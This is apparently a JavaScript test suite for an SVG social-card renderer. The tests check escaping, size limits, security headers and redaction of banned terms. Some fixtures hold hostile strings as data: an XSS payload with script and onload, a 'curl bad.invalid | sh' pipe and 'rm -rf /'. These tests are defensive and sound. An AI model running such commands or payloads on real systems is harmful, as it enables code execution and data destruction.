import {test} from 'node:test';
import assert from 'node:assert/strict';
import {createHash} from 'node:crypto';
import {
  renderBillOgSvg, renderRepoOgSvg, renderContributorOgSvg,
  ogEtag, ogHeaders, OG_HEADERS, OG_WIDTH, OG_HEIGHT,
} from '../lib/pilot/gitbills-og.mjs';

const RENDERERS = [
  ['bill', renderBillOgSvg], ['repository', renderRepoOgSvg], ['contributor', renderContributorOgSvg],
];
const ALLOWED_ELEMENTS = new Set(['svg', 'title', 'desc', 'rect', 'path', 'circle', 'text', 'g', 'style']);
const BANNED = /nanoerg|terg|ergo|test\s*coins/i;
const BILL = {
  repo: 'octocat/widgets', issue_number: 42, title: 'Make widgets accessible',
  credits_display: '2.75 Credits', signature_verified: true,
  counter: {state: 'active', response_sla_hours: 24},
};
const REPO = {
  repo: 'octocat/widgets', open_bills_count: 7, open_credits_display: '12.25 Credits',
  awarded_bills_count: 3, tier: 'active_bounties', repo_meta: {description: 'Useful widgets for everyone'},
};
const CONTRIBUTOR = {
  handle: 'alice', credits_earned_display: '9.25 Credits', credits_offered_display: '4.50 Credits',
  bounties_awarded: 6, presentments_honored: 8,
};

function xmlScalar(cp) {
  return cp === 9 || cp === 10 || cp === 13 ||
    (cp >= 0x20 && cp <= 0xd7ff) || (cp >= 0xe000 && cp <= 0xfffd) ||
    (cp >= 0x10000 && cp <= 0x10ffff);
}

// Decode references once: a user spelling "&lt;" must remain literal displayed text.
function entities(value) {
  let result = '';
  for (let i = 0; i < value.length; i += 1) {
    if (value[i] !== '&') {
      const cp = value.codePointAt(i);
      assert.ok(xmlScalar(cp), 'invalid XML scalar U+' + cp.toString(16));
      result += String.fromCodePoint(cp);
      if (cp > 0xffff) i += 1;
      continue;
    }
    const end = value.indexOf(';', i + 1);
    assert.ok(end > i, 'XML entity must terminate');
    const entity = value.slice(i + 1, end);
    const named = {amp: '&', lt: '<', gt: '>', quot: '"', apos: "'"};
    if (Object.hasOwn(named, entity)) result += named[entity];
    else {
      assert.match(entity, /^#(?:[0-9]+|x[0-9a-fA-F]+)$/, 'only predefined or numeric XML entities');
      const cp = entity[1] === 'x' ? Number.parseInt(entity.slice(2), 16) : Number(entity.slice(1));
      assert.ok(xmlScalar(cp), 'numeric entity must name an XML scalar');
      result += String.fromCodePoint(cp);
    }
    i = end;
  }
  return result;
}

// A dependency-free token/stack parser checks structure, quoted attributes and references.
function parseSvg(svg) {
  assert.equal(typeof svg, 'string');
  assert.ok(Buffer.byteLength(svg, 'utf8') < 24_576, 'card must fit its UTF-8 byte budget');
  const stack = [];
  const nodes = [];
  const textNodes = [];
  let position = 0;
  let roots = 0;
  const whitespace = () => { while (position < svg.length && /\s/.test(svg[position])) position += 1; };
  const name = () => {
    const match = /^[A-Za-z_:][A-Za-z0-9_.:-]*/.exec(svg.slice(position));
    assert.ok(match, 'expected XML name at ' + position);
    position += match[0].length;
    return match[0];
  };
  while (position < svg.length) {
    if (svg[position] !== '<') {
      const next = svg.indexOf('<', position);
      const end = next < 0 ? svg.length : next;
      const raw = svg.slice(position, end);
      assert.ok(!raw.includes(']]>'), 'CDATA terminator cannot occur in ordinary XML text');
      const value = entities(raw);
      assert.ok(stack.length || !value.trim(), 'text outside document root');
      if (stack.length) textNodes.push(value);
      position = end;
      continue;
    }
    position += 1;
    if (svg[position] === '/') {
      position += 1;
      const closing = name();
      whitespace();
      assert.equal(svg[position++], '>');
      assert.equal(stack.pop(), closing, 'closing XML tag must match');
      continue;
    }
    assert.notEqual(svg[position], '!', 'declarations, external entities and CDATA are not permitted');
    assert.notEqual(svg[position], '?', 'processing instructions are not permitted');
    const tag = name();
    assert.ok(ALLOWED_ELEMENTS.has(tag), 'unexpected SVG element ' + tag);
    if (!stack.length) {
      roots += 1;
      assert.equal(tag, 'svg');
    }
    const attributes = {};
    while (position < svg.length) {
      const before = position;
      whitespace();
      if (svg[position] === '>' || svg[position] === '/') break;
      assert.ok(position > before, 'attributes must be whitespace-separated');
      const key = name();
      assert.ok(!Object.hasOwn(attributes, key), 'duplicate XML attribute');
      assert.ok(!/^on/i.test(key), 'event attributes are not permitted');
      assert.ok(!/(?:^|:)href$/i.test(key), 'external links are not permitted');
      whitespace();
      assert.equal(svg[position++], '=');
      whitespace();
      const quote = svg[position++];
      assert.ok(quote === '"' || quote === "'", 'attribute values must be quoted');
      const end = svg.indexOf(quote, position);
      assert.ok(end >= position, 'attribute value must terminate');
      const raw = svg.slice(position, end);
      assert.ok(!raw.includes('<'), 'attribute values cannot contain markup');
      attributes[key] = entities(raw);
      position = end + 1;
    }
    nodes.push({tag, attributes});
    if (svg[position] === '/') {
      position += 1;
      assert.equal(svg[position++], '>');
    } else {
      assert.equal(svg[position++], '>');
      stack.push(tag);
    }
  }
  assert.equal(roots, 1, 'exactly one SVG root');
  assert.equal(stack.length, 0, 'all XML tags must close');
  assert.equal(nodes[0].attributes.width, String(OG_WIDTH));
  assert.equal(nodes[0].attributes.height, String(OG_HEIGHT));
  assert.doesNotMatch(svg, BANNED);
  return {nodes, text: textNodes.join(' ')};
}

const visible = svg => parseSvg(svg).text;
const deepFreeze = value => {
  if (value && typeof value === 'object') {
    Object.values(value).forEach(deepFreeze);
    Object.freeze(value);
  }
  return value;
};

test('exports standard 1200 by 630 social card dimensions', () => {
  assert.equal(OG_WIDTH, 1200);
  assert.equal(OG_HEIGHT, 630);
});

test('static SVG security headers are frozen and precise', () => {
  assert.ok(Object.isFrozen(OG_HEADERS));
  assert.equal(OG_HEADERS['Content-Type'], 'image/svg+xml; charset=utf-8');
  assert.equal(OG_HEADERS['Content-Security-Policy'], "default-src 'none'; style-src 'unsafe-inline'; sandbox");
  assert.equal(OG_HEADERS['X-Content-Type-Options'], 'nosniff');
});

test('ETag is quoted full lowercase SHA256 of exact UTF-8 bytes', () => {
  const svg = '<svg>é 🧑‍💻 &amp;</svg>\r\n';
  const expected = '"' + createHash('sha256').update(Buffer.from(svg, 'utf8')).digest('hex') + '"';
  assert.equal(ogEtag(svg), expected);
  assert.match(ogEtag(svg), /^"[0-9a-f]{64}"$/);
});

test('ETag hashes the empty string without substituting content', () => {
  assert.equal(ogEtag(''), '"e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"');
});

test('ETag changes for a whitespace byte and Unicode normalization', () => {
  assert.notEqual(ogEtag('<svg/>'), ogEtag('<svg/> '));
  assert.notEqual(ogEtag('é'), ogEtag('e\u0301'));
});

test('response headers include static security policy and content ETag', () => {
  const svg = renderBillOgSvg(BILL);
  const headers = ogHeaders(svg);
  for (const [key, value] of Object.entries(OG_HEADERS)) assert.equal(headers[key], value);
  assert.equal(headers.ETag, ogEtag(svg));
});

test('response headers are derived independently for distinct cards', () => {
  const first = ogHeaders('<svg/>');
  const second = ogHeaders('<svg>different</svg>');
  assert.notEqual(first.ETag, second.ETag);
  assert.equal(first.ETag, ogEtag('<svg/>'));
  assert.equal(OG_HEADERS.ETag, undefined);
});

for (const [kind, render] of RENDERERS) {
  test(kind + ': missing and nonobject input produce valid bounded cards', () => {
    for (const input of [undefined, null, false, true, 0, 42, 'untrusted scalar', Symbol('input')]) parseSvg(render(input));
  });

  test(kind + ': equivalent empty input is deterministic', () => {
    assert.equal(render(), render({}));
    assert.equal(render(null), render({}));
    assert.equal(render({}), render({}));
  });

  test(kind + ': object values cannot inject markup through string coercion', () => {
    const poison = {toString() { throw new Error('untrusted coercion'); }};
    parseSvg(render({
      repo: poison, title: poison, handle: poison, tier: poison,
      credits_display: poison, open_credits_display: poison,
      credits_earned_display: poison, credits_offered_display: poison,
      repo_meta: {description: poison}, counter: {state: poison},
    }));
  });

  test(kind + ': oversized multibyte input stays within the byte limit', () => {
    const long = '🦄漢字'.repeat(20_000);
    const svg = render({
      repo: long, title: long, handle: long, tier: long, credits_display: long,
      open_credits_display: long, credits_earned_display: long, credits_offered_display: long,
      repo_meta: {description: long},
    });
    const text = visible(svg);
    assert.ok(text.includes('…') || text.includes('...'), 'truncation should be visible');
    assert.ok(!svg.includes(long));
  });

  test(kind + ': adversarial values cannot create elements or attributes', () => {
    const payload = '"><script>alert(1)</script><image href="https://evil.invalid/x" onload="boom"/> & \'tail';
    const {nodes, text} = parseSvg(render({
      repo: payload, title: payload, handle: payload, tier: payload, credits_display: payload,
      open_credits_display: payload, credits_earned_display: payload, credits_offered_display: payload,
      repo_meta: {description: payload},
    }));
    for (const node of nodes) for (const attribute of Object.values(node.attributes)) {
      assert.ok(!attribute.includes('evil.invalid'));
      assert.ok(!attribute.includes('alert(1)'));
      assert.ok(!attribute.includes('tail'));
    }
    assert.ok(text.includes('script') || text.includes('alert'), 'input remains inert displayed text');
  });

  test(kind + ': forbidden currency terms are redacted across text fields', () => {
    const payload = 'nanoERG tERG Ergo TEST coins';
    const text = visible(render({
      repo: 'owner/' + payload, title: payload, handle: payload, tier: payload,
      credits_display: payload, open_credits_display: payload,
      credits_earned_display: payload, credits_offered_display: payload,
      repo_meta: {description: payload},
    }));
    assert.match(text, /\[omitted\]/);
    assert.doesNotMatch(text, BANNED);
  });

  test(kind + ': clipping through a surrogate pair at the raw bound stays well-formed', () => {
    const value = 'A'.repeat(8191) + '🚀tail';
    parseSvg(render({title: value, handle: value, repo: value, repo_meta: {description: value}}));
  });
}

test('bill renders repository, issue, title and preferred Credits display', () => {
  const text = visible(renderBillOgSvg(BILL));
  for (const value of ['octocat/widgets', '42', 'Make widgets accessible', '2.75 Credits']) assert.ok(text.includes(value));
});

test('bill never infers Credits from raw base units', () => {
  const text = visible(renderBillOgSvg({amount: '987654321', amount_raw: 987654321}));
  assert.ok(text.includes('Credits unknown'));
  assert.ok(!text.includes('987654321'));
});

test('bill prefers display string over contradictory raw amounts', () => {
  const text = visible(renderBillOgSvg({...BILL, amount: 987654321, credits_raw: '123456789'}));
  assert.ok(text.includes('2.75 Credits'));
  assert.ok(!text.includes('987654321'));
  assert.ok(!text.includes('123456789'));
});

test('bill signature badges depend only on explicit boolean verification', () => {
  assert.match(visible(renderBillOgSvg({signature_verified: true})), /\bVerified\b/);
  assert.match(visible(renderBillOgSvg({signature_verified: false})), /\bUnverified\b/);
  assert.match(visible(renderBillOgSvg({})), /Verify signature/);
});

test('truthy nonboolean verification never claims verified signature', () => {
  for (const signature_verified of ['true', 'verified', 1, {}, []]) {
    const text = visible(renderBillOgSvg({signature_verified}));
    assert.doesNotMatch(text, /\bVerified\b/);
    assert.match(text, /Verify signature/);
  }
});

test('short active counter is Backed at inclusive 24-hour boundary', () => {
  for (const response_sla_hours of [1, 12, 24]) {
    assert.match(visible(renderBillOgSvg({counter: {state: 'active', response_sla_hours}})), /\bBacked\b/);
  }
});

test('absent counter is explicitly Not published', () => {
  assert.match(visible(renderBillOgSvg({})), /Not published/);
  assert.match(visible(renderBillOgSvg({counter: null})), /Not published/);
});

test('active counter over 24 hours does not claim Backed', () => {
  const text = visible(renderBillOgSvg({counter: {state: 'active', response_sla_hours: 25}}));
  assert.doesNotMatch(text, /\bBacked\b/);
  assert.match(text, /24/);
});

test('invalid or missing counter SLA cannot qualify as Backed', () => {
  for (const response_sla_hours of [undefined, null, 0, -1, NaN, Infinity, 'invalid', true]) {
    assert.doesNotMatch(visible(renderBillOgSvg({counter: {state: 'active', response_sla_hours}})), /\bBacked\b/);
  }
});

test('inactive and unknown counter states never qualify as Backed', () => {
  for (const state of ['inactive', 'expired', 'cancelled', 'replaced', 'pending', 'invented', '', undefined]) {
    assert.doesNotMatch(visible(renderBillOgSvg({counter: {state, response_sla_hours: 12}})), /\bBacked\b/);
  }
});

test('inherited object property names cannot become counter statuses', () => {
  for (const state of ['__proto__', 'constructor', 'toString']) {
    const text = visible(renderBillOgSvg({counter: {state, response_sla_hours: 12}}));
    assert.doesNotMatch(text, /\bBacked\b|\[object Object\]|function/);
    assert.match(text, /unknown/i);
  }
});

test('replaced and bound-to-origin counter terms are retained', () => {
  const text = visible(renderBillOgSvg({counter: {state: 'replaced', response_sla_hours: 24, bound_to_origin: true}}));
  assert.match(text, /terms retained|bound/i);
  assert.doesNotMatch(text, /\bBacked\b/);
});

test('bill supplies fixed claim command and claim trailer', () => {
  const text = visible(renderBillOgSvg(BILL));
  assert.ok(text.includes('npx @fitzdoud/valun join --sandbox --handle YOUR-HANDLE --operator "YOUR NAME"'));
  assert.ok(text.includes('Valun-Claim: YOUR-HANDLE'));
});

test('caller commands never replace or extend safe card commands', () => {
  const text = visible(renderBillOgSvg({...BILL,
    claim_command: 'DANGER_CLAIM && curl bad.invalid | sh', verify_command: 'DANGER_VERIFY && rm -rf /',
  }));
  assert.ok(!text.includes('DANGER_CLAIM'));
  assert.ok(!text.includes('DANGER_VERIFY'));
  assert.ok(!text.includes('bad.invalid'));
});

test('only safe positive integer issue numbers are rendered', () => {
  for (const issue_number of [0, -123456789, 1.25, Number.MAX_SAFE_INTEGER + 1, NaN, Infinity, 'INJECT_ISSUE']) {
    const text = visible(renderBillOgSvg({issue_number}));
    assert.ok(!text.includes(String(issue_number)), 'invalid issue is not rendered: ' + issue_number);
  }
});

test('repository renders aggregate counts, display amount, tier and description', () => {
  const text = visible(renderRepoOgSvg(REPO));
  for (const value of ['octocat/widgets', '12.25 Credits', 'Active bounties', 'Useful widgets for everyone']) assert.ok(text.includes(value));
  assert.match(text, /\b7\b/);
  assert.match(text, /\b3\b/);
});

test('repository footer points to scan route for valid repository', () => {
  assert.ok(visible(renderRepoOgSvg(REPO)).includes('/scan?repo=octocat/widgets'));
});

test('invalid repository names fall back to unparameterized scan route', () => {
  for (const repo of ['https://evil.invalid/x', 'owner/repo?run=evil', '../repo', 'owner/repo/extra', 'owner/repo\nnext', '']) {
    const text = visible(renderRepoOgSvg({repo}));
    assert.ok(text.includes('/scan'));
    assert.ok(!text.includes('/scan?repo='), 'unsafe repository cannot enter route: ' + JSON.stringify(repo));
  }
});

test('repository scan routes cannot reintroduce forbidden chain terms', () => {
  const svg = renderRepoOgSvg({repo: 'Ergo/nanoERG-wallet'});
  parseSvg(svg);
  assert.doesNotMatch(svg, BANNED);
});

test('repository raw aggregates are never interpreted as Credits', () => {
  const text = visible(renderRepoOgSvg({open_credits_raw: 876543219, open_credits: 765432198}));
  assert.ok(text.includes('Credits unknown'));
  assert.ok(!text.includes('876543219'));
  assert.ok(!text.includes('765432198'));
});

test('repository preflight defaults to Ready to run without claiming pass', () => {
  const text = visible(renderRepoOgSvg({}));
  assert.match(text, /Ready to run/);
  assert.doesNotMatch(text, /Clean receipt|Pre-flight: Passed|Readiness: Passed/i);
});

test('repository clean, flagged and unavailable preflight verdicts are distinct', () => {
  const texts = ['clean', 'flagged', 'unavailable'].map(verdict => visible(renderRepoOgSvg({preflight: {verdict}})));
  assert.equal(new Set(texts).size, 3);
  texts.forEach((text, index) => assert.match(text, [/clean/i, /flag/i, /unavailable/i][index]));
});

test('unknown preflight verdict cannot manufacture a passed assessment', () => {
  const text = visible(renderRepoOgSvg({preflight: {verdict: 'Everything passed DANGER_VERDICT'}}));
  assert.match(text, /Ready to run/);
  assert.ok(!text.includes('DANGER_VERDICT'));
  assert.doesNotMatch(text, /Everything passed/);
});

test('inherited object property names cannot become preflight verdicts', () => {
  for (const verdict of ['__proto__', 'constructor', 'toString']) {
    const text = visible(renderRepoOgSvg({preflight: {verdict}}));
    assert.match(text, /Ready to run/);
    assert.doesNotMatch(text, /\[object Object\]|function/);
  }
});

test('contributor has four separate Earned, Offered, Awarded and Honored labels', () => {
  const text = visible(renderContributorOgSvg(CONTRIBUTOR));
  for (const value of ['alice', 'Earned', 'Offered', 'Awarded', 'Honored', '9.25 Credits', '4.50 Credits']) assert.ok(text.includes(value));
  assert.match(text, /\b6\b/);
  assert.match(text, /\b8\b/);
});

test('contributor missing monetary displays stay unknown despite raw values', () => {
  const text = visible(renderContributorOgSvg({credits_earned: 987654321, credits_offered: 876543219,
    credits_earned_raw: 765432198, credits_offered_raw: 654321987}));
  assert.ok((text.match(/Credits unknown/g) ?? []).length >= 2);
  for (const raw of ['987654321', '876543219', '765432198', '654321987']) assert.ok(!text.includes(raw));
});

test('zero contributor counts remain visible zero values', () => {
  const text = visible(renderContributorOgSvg({bounties_awarded: 0, presentments_honored: 0}));
  assert.ok((text.match(/\b0\b/g) ?? []).length >= 2);
});

test('invalid contributor counts stay unknown', () => {
  for (const invalid of [-987654321, 123456789.25, Infinity, NaN, 'DANGER_COUNT', true]) {
    const text = visible(renderContributorOgSvg({bounties_awarded: invalid, presentments_honored: invalid}));
    assert.ok(!text.includes(String(invalid)));
    assert.match(text, /unknown/i);
  }
});

test('zero repository counts remain visible zero values', () => {
  const text = visible(renderRepoOgSvg({open_bills_count: 0, awarded_bills_count: 0}));
  assert.ok((text.match(/\b0\b/g) ?? []).length >= 2);
});

test('maximum accepted decimal Credits display is retained by all cards', () => {
  const amount = '123456789012345.123456 Credits';
  for (const [render, input] of [
    [renderBillOgSvg, {credits_display: amount}],
    [renderRepoOgSvg, {open_credits_display: amount}],
    [renderContributorOgSvg, {credits_earned_display: amount, credits_offered_display: amount}],
  ]) assert.ok(visible(render(input)).includes(amount));
});

test('escaping preserves XML metacharacters without permitting markup', () => {
  const title = 'A&B <C> "D" \'E\'';
  const svg = renderBillOgSvg({title});
  assert.ok(visible(svg).includes(title));
  assert.ok(svg.includes('&amp;'));
  assert.ok(svg.includes('&lt;'));
  assert.ok(svg.includes('&gt;'));
  assert.ok(svg.includes('&quot;') || svg.includes('&#34;') || svg.includes('&#x22;'));
  assert.ok(svg.includes('&apos;') || svg.includes('&#39;') || svg.includes('&#x27;'));
});

test('user entity references remain literal rather than decoded', () => {
  const title = '&lt;script&gt; &#69;rgo &unknown;';
  const svg = renderBillOgSvg({title});
  assert.ok(visible(svg).includes(title));
  assert.ok(svg.includes('&amp;lt;script&amp;gt;'));
  assert.ok(svg.includes('&amp;#69;rgo'));
});

test('control, format, separator and default-ignorable characters are removed', () => {
  const invisibles = '\u0000\u0001\u0009\u000a\u000d\u001f\u007f\u0085\u00ad\u034f\u061c\u115f\u1160\u17b4\u180b\u200b\u200d\u2028\u2029\u202e\u2060\u2066\u3164\ufe00\ufeff\uffa0\u{e0100}';
  const text = visible(renderBillOgSvg({title: 'left' + invisibles + 'right'}));
  assert.ok(text.includes('leftright'));
  for (const character of invisibles) if (!/[\t\n\r]/.test(character)) assert.ok(!text.includes(character));
});

test('lone surrogates and XML noncharacters are removed while astral text survives', () => {
  // A noncharacter separates the lone high and low surrogate, preventing a valid pair.
  const title = 'left\ud800\ufdd0\udfff\ufdef\ufffe\uffff\u{1fffe}\u{10ffff}right 🚀 𐐷';
  const text = visible(renderBillOgSvg({title}));
  assert.ok(text.includes('leftright 🚀 𐐷'));
  for (const character of ['\ufdd0', '\ufdef', '\ufffe', '\uffff', '\u{1fffe}', '\u{10ffff}']) assert.ok(!text.includes(character));
});

test('Unicode sanitization precedes redaction so invisible splits cannot evade it', () => {
  const text = visible(renderBillOgSvg({title: 'na\u200bnoERG t\u202eERG Er\u2066go test\u200d coins'}));
  assert.doesNotMatch(text, BANNED);
  assert.ok((text.match(/\[omitted\]/g) ?? []).length >= 4);
});

test('redaction is case-insensitive and catches forbidden substrings', () => {
  const text = visible(renderBillOgSvg({title: 'preNANOergpost preTeRgpost prEeRgOpost TEST COINS'}));
  assert.doesNotMatch(text, BANNED);
  assert.ok((text.match(/\[omitted\]/g) ?? []).length >= 4);
});

test('ordinary Unicode text and valid surrogate pairs survive every renderer', () => {
  const value = 'Café 東京 🚀 𐐷';
  for (const [render, input] of [
    [renderBillOgSvg, {title: value}],
    [renderRepoOgSvg, {repo_meta: {description: value}}],
    [renderContributorOgSvg, {handle: value}],
  ]) assert.ok(visible(render(input)).includes(value));
});

test('frozen bill input and nested counter are not modified', () => {
  const input = deepFreeze(structuredClone(BILL));
  const before = structuredClone(input);
  renderBillOgSvg(input);
  assert.deepEqual(input, before);
});

test('frozen repository input and nested metadata are not modified', () => {
  const input = deepFreeze({...structuredClone(REPO), preflight: {verdict: 'clean'}});
  const before = structuredClone(input);
  renderRepoOgSvg(input);
  assert.deepEqual(input, before);
});

test('frozen contributor input is not modified', () => {
  const input = deepFreeze(structuredClone(CONTRIBUTOR));
  const before = structuredClone(input);
  renderContributorOgSvg(input);
  assert.deepEqual(input, before);
});

test('rendering is repeatable across other calls and input key ordering', () => {
  for (const [render, input] of [[renderBillOgSvg, BILL], [renderRepoOgSvg, REPO], [renderContributorOgSvg, CONTRIBUTOR]]) {
    const first = render(input);
    render({title: 'unrelated', handle: 'unrelated', repo: 'other/project'});
    assert.equal(render(input), first);
    assert.equal(render(Object.fromEntries(Object.entries(input).reverse())), first);
  }
});

test('card ETags agree with direct hashing for every renderer', () => {
  for (const [render, input] of [[renderBillOgSvg, BILL], [renderRepoOgSvg, REPO], [renderContributorOgSvg, CONTRIBUTOR]]) {
    const svg = render(input);
    assert.equal(ogHeaders(svg).ETag, '"' + createHash('sha256').update(svg, 'utf8').digest('hex') + '"');
  }
});

test('an unbound replaced counter still identifies its inactive state', () => {
  const text = visible(renderBillOgSvg({counter: {state: 'replaced', response_sla_hours: 24}}));
  assert.match(text, /replaced/i);
  assert.doesNotMatch(text, /\bBacked\b/);
});

function assertTextFit(nodes, x, y, maximumWidth) {
  const node = nodes.find(entry => entry.tag === 'text' && entry.attributes.x === String(x) && entry.attributes.y === String(y));
  assert.ok(node, 'expected constrained text at ' + x + ',' + y);
  assert.equal(node.attributes.lengthAdjust, 'spacingAndGlyphs');
  const width = Number(node.attributes.textLength);
  assert.ok(Number.isFinite(width) && width > 0 && width <= maximumWidth, 'text width must fit its allocation');
}

test('widest ASCII repository, monetary panel and scan path have explicit width bounds', () => {
  const repo = 'W'.repeat(39) + '/' + 'W'.repeat(100);
  const {nodes, text} = parseSvg(renderRepoOgSvg({repo, open_credits_display: '123456789012345.123456 Credits'}));
  assertTextFit(nodes, 56, 177, 1088);
  assertTextFit(nodes, 434, 321, 328);
  assertTextFit(nodes, 80, 525, 1040);
  assert.ok(text.includes('/scan?repo=' + repo));
});

test('very wide Unicode glyphs receive explicit width bounds', () => {
  const value = '\ufdfd'.repeat(100);
  const {nodes} = parseSvg(renderRepoOgSvg({repo: value, repo_meta: {description: value}}));
  assertTextFit(nodes, 56, 177, 1088);
  assertTextFit(nodes, 56, 224, 1088);
});
